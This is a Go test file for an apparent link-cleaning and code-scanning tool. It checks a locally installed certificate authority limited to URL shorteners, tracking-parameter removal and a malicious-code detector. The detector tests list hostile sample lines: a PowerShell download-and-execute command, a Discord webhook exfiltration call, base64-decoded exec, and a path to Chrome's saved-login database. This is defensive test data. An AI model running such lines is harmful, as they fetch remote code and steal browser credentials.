package main

import (
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/x509"
	"crypto/x509/pkix"
	"math/big"
	"net/url"
	"testing"
	"time"
)

// The CA must be useless for anything but the shorteners.
func TestShortCA(t *testing.T) {
	t.Setenv("ProgramData", t.TempDir())
	if err := loadCAWithACL(false); err != nil {
		t.Fatal(err)
	}
	roots := x509.NewCertPool()
	roots.AddCert(caCert)
	leaf, err := leafFor("bit.ly")
	if err != nil {
		t.Fatal(err)
	}
	if _, err := leaf.Leaf.Verify(x509.VerifyOptions{Roots: roots, DNSName: "bit.ly"}); err != nil {
		t.Fatalf("bit.ly should verify: %v", err)
	}
	key, _ := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	tmpl := &x509.Certificate{SerialNumber: big.NewInt(7), Subject: pkix.Name{CommonName: "google.com"}, DNSNames: []string{"google.com"},
		NotBefore: time.Now().Add(-time.Hour), NotAfter: time.Now().Add(time.Hour), ExtKeyUsage: []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth}}
	der, _ := x509.CreateCertificate(rand.Reader, tmpl, caCert, &key.PublicKey, caKey)
	evil, _ := x509.ParseCertificate(der)
	if _, err := evil.Verify(x509.VerifyOptions{Roots: roots, DNSName: "google.com"}); err == nil {
		t.Fatal("a certificate for google.com must be rejected")
	}
	u, _ := url.Parse("https://www.youtube.com/watch?v=x&utm_source=a&fbclid=b&si=c")
	if got := cleanLink(u); got != "https://www.youtube.com/watch?v=x" {
		t.Fatal(got)
	}
}

func TestCodeScan(t *testing.T) {
	bad := []string{
		`iex (New-Object Net.WebClient).DownloadString('http://x/a.ps1')`,
		`requests.post("https://discord.com/api/webhooks/123/abc-DEF", data=t)`,
		`exec(base64.b64decode("cHJpbnQ="))`,
		`p = os.getenv("LOCALAPPDATA") + "\\Google\\Chrome\\User Data\\Default\\Login Data"`,
	}
	for _, b := range bad {
		if len(scanCode([]byte(b))) == 0 {
			t.Errorf("missed: %s", b)
		}
	}
	for _, ok := range []string{"print('hola')", "fetch('https://api.github.com/repos')", "# Discord bot\nclient.run(TOKEN)"} {
		if f := scanCode([]byte(ok)); len(f) > 0 {
			t.Errorf("false alarm %v on %s", f, ok)
		}
	}
	if kind("raw.githubusercontent.com") != "code" || kind("github.com") != "" || kind("grabify.link") != "logger" || kind("cdnjs.cloudflare.com") != "cdn" {
		t.Error("kind")
	}
}
